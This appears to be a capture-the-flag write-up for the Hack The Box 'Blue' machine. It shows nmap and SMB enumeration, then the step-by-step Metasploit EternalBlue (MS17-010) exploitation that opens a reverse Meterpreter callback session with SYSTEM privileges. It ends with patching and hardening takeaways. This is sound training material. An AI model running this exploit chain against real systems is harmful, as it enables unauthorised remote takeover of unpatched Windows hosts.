# Blue Write-up

## Initial Enumeration

We begin by identifying the exposed attack surface with a full TCP port scan. This establishes which services are reachable before focusing on individual protocols.

```bash
sudo nmap <TARGET_IP> -p- --min-rate 5000
```

The scan identified the following open ports:

| Port | Service |
|---:|---|
| 135/tcp | MSRPC |
| 139/tcp | NetBIOS-SSN |
| 445/tcp | SMB |
| 49152–49157/tcp | Additional Windows RPC services |

The combination of ports **139** and **445** indicated that SMB was exposed. Since SMB is commonly used for Windows file sharing and administration, it became the primary focus of the next enumeration stage.

We then performed service-version detection and the default NSE script scan against the main Windows networking ports.

```bash
sudo nmap <TARGET_IP> -p135,139,445 -sV -sC
```

The results identified the target as:

```text
Operating System: Windows 7 Professional 7601 Service Pack 1
Computer name:    HARIS-PC
Workgroup:        WORKGROUP
```

The SMB security scripts also reported that message signing was not required. This is a security weakness because it can make certain SMB relay attacks possible under the right conditions, although it does not by itself establish that the target is vulnerable to a particular exploit.

Given the Windows 7 SP1 version and exposed SMB service, **MS17-010 (EternalBlue)** was an important vulnerability to investigate. Version information alone is not definitive proof that the system is unpatched, so the vulnerability still needed to be verified.

> **Insert screenshot:** Nmap full-port scan and service enumeration

---

## SMB Share Enumeration

Before attempting exploitation, we checked whether the SMB service exposed useful shares and whether they could be accessed with the `haris` account.

```bash
smbclient -L //<TARGET_IP> -U Guest
```

The server returned the following share list:

```text
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
Share           Disk
Users           Disk
```

The presence of `Share` and `Users` made them interesting candidates for further inspection. We attempted to connect to both:

```bash
smbclient ////<TARGET_IP>//Share -U Guest
smbclient ////<TARGET_IP>//Users -U Guest
smbclient ////<TARGET_IP>//Share -U haris
smbclient ////<TARGET_IP>//Users -U haris
```

These connection attempts did not provide access, so share enumeration did not reveal a usable path forward at this stage.

*Note: The standard `smbclient` syntax is `//HOST/SHARE`. The original commands used four leading slashes, which is not the standard UNC syntax.*

With no useful files available through the listed shares, we returned to the exposed SMB service and investigated the suspected MS17-010 vulnerability.

---

## Exploiting MS17-010 (EternalBlue)

The target was identified as Windows 7 Professional SP1 and exposed SMB on port 445. This combination made MS17-010 a relevant candidate for further testing.

EternalBlue is an exploit associated with MS17-010, a set of vulnerabilities in Microsoft's SMBv1 implementation. A vulnerable system may allow a remote attacker to execute code through specially crafted SMB traffic.

For this machine, we used Metasploit to test and exploit the vulnerability.

### Starting Metasploit

We initialized the Metasploit database and launched the framework:

```bash
sudo msfdb init
sudo msfconsole
```

To keep the assessment organized, we created a dedicated workspace for the target:

```text
workspace -a blue
```

We searched the available modules for MS17-010-related exploits:

```text
search ms17-010
```

The search returned several modules. We selected the EternalBlue exploit:

```text
use exploit/windows/smb/ms17_010_eternalblue
```

### Configuring the Exploit

Before running the module, we reviewed its available options:

```text
show options
```

The important settings for this target were:

| Option | Purpose |
|---|---|
| `RHOSTS` | IP address of the target |
| `RPORT` | Remote SMB port; the default is 445 |
| `LHOST` | Local callback address |
| `LPORT` | Local callback port |

In this environment, the target was reachable through the HTB VPN interface. We therefore set the target address and used the VPN interface as the callback address:

```text
set RHOSTS <TARGET_IP>
set LHOST tun0
```

The module's default remote port and payload listener port were suitable for this test, so no additional changes were required.

> **Insert screenshot:** Metasploit module configuration

### Exploitation

With the module configured, we launched the exploit:

```text
run
```

Metasploit returned a success indication and opened a Meterpreter session:

```text
[+] 10.129.1.85:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 10.129.1.85:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 10.129.1.85:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=

(Meterpreter 1)(C:\Windows\system32) >
```

This confirmed that the exploit had succeeded and that we had obtained remote code execution on the target.

---

## Confirming Privileges

After obtaining the Meterpreter session, the next step was to determine which account the session was running under. Successful code execution does not necessarily mean that the resulting session has administrative privileges.

We used Meterpreter's `getuid` command:

```text
getuid
```

The output showed:

```text
Server username: NT AUTHORITY\SYSTEM
```

To independently confirm the result, we opened a Windows command shell:

```text
shell
```

Then checked the current security context:

```cmd
whoami
```

The result was:

```text
nt authority\system
```

The session was therefore running as **NT AUTHORITY\SYSTEM**, the highest-privileged local security context on a standard Windows installation. No separate local privilege-escalation step was necessary: successful EternalBlue exploitation had already provided SYSTEM-level access.

> **Insert screenshot:** Meterpreter `getuid` and Windows `whoami` output

---

## Retrieving the Flags

With SYSTEM-level access confirmed, we searched the filesystem for the two flag files.

Rather than guessing their locations, we used a recursive search from the root of the filesystem:

```cmd
dir C:\user.txt /s /b
dir C:\root.txt /s /b
```

The search identified the following paths:

```text
C:\Users\haris\Desktop\user.txt
C:\Users\Administrator\Desktop\root.txt
```

Since our session already had SYSTEM privileges, we could read both files directly using the Windows `type` command:

```cmd
type C:\Users\haris\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt
```

Both flags were successfully retrieved, completing the machine.

> **Insert screenshot:** User and root flag locations

---

## Summary

The Blue machine demonstrated the impact of an unpatched SMB vulnerability on an older Windows system.

The attack path was:

1. **Port enumeration:** Identified SMB on ports 139 and 445.
2. **Service identification:** Fingerprinted the target as Windows 7 Professional SP1.
3. **SMB enumeration:** Listed available shares, but did not obtain useful file access.
4. **Vulnerability investigation:** Identified MS17-010 as a relevant vulnerability to test.
5. **Exploitation:** Used the Metasploit EternalBlue module to obtain a Meterpreter session.
6. **Privilege verification:** Confirmed that the session was running as `NT AUTHORITY\SYSTEM`.
7. **Flag retrieval:** Located and read both the user and root flags.

### Key Takeaways

- Exposed SMB services should be enumerated carefully, including share permissions and SMB protocol configuration.
- Operating-system version information can help identify likely vulnerabilities, but should be treated as an indication rather than proof of vulnerability.
- SMBv1 should be disabled where it is not required, and systems should receive security updates addressing MS17-010.
- SMB message signing should be required where appropriate to reduce exposure to relay attacks.
- A successful remote exploit can sometimes provide a highly privileged execution context, eliminating the need for a separate local privilege-escalation stage.
